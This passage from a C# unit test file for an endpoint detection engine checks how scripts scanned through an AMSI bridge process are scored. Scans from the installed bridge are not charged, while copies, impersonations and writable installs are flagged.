        if (started) e.Ingest(new Signal { Kind = SignalKind.ProcessStart, Pid = P, ParentPid = 700, ProcessName = Path.GetFileName(image), ImagePath = image, CommandLine = image, TimestampUtc = at });
        if (loaded is not null) e.Ingest(new Signal { Kind = SignalKind.ImageLoad, Pid = P, ProcessName = Path.GetFileName(loaded), FilePath = loaded, TimestampUtc = at.AddMilliseconds(500) });
        e.Ingest(new Signal { Kind = SignalKind.ScriptContent, Pid = P, ProcessName = "BruceEDR.AvBridge", ScriptText = ScannedScript, Detail = $@"amsi;app={app};content=C:\Users\u\Downloads\x.ps1", TimestampUtc = at.AddSeconds(1) });
        return e.SnapshotOne(P)?.Score ?? 0;
    }

    [Fact]
    public void A_script_the_installed_bridge_scans_is_not_charged_to_it_and_one_from_any_other_copy_is()
    {
        Assert.Equal(0, ScanScore(Bridge));                                                             // a scan that has ended by now
        Assert.Equal(0, ScanScore(Bridge, runs: Bridge));
        Assert.Equal(0, ScanScore("BruceEDR.AvBridge.exe", runs: Bridge));

        Assert.True(ScanScore(Temp + "BruceEDR.AvBridge.exe") > 0, "a copy in a user's folder");
        Assert.True(ScanScore("BruceEDR.AvBridge.exe") > 0, "only the name is known");
        Assert.True(ScanScore(Bridge, writeRisk: "Users can change it") > 0, "an install a standard user can write to");
        Assert.True(ScanScore(Bridge, runs: Temp + "BruceEDR.AvBridge.exe") > 0, "the kernel says another file runs");
        Assert.True(ScanScore(Bridge, started: false, loaded: Bridge) > 0, "a process whose start was not seen and that cannot be read");
        Assert.True(ScanScore(Bridge, app: @"PowerShell_C:\Windows\System32") > 0, "PowerShell hosted inside the bridge");
        Assert.True(ScanScore(Bridge, app: "BruceEDRx") > 0, "another AMSI name that only starts the same");
    }
}
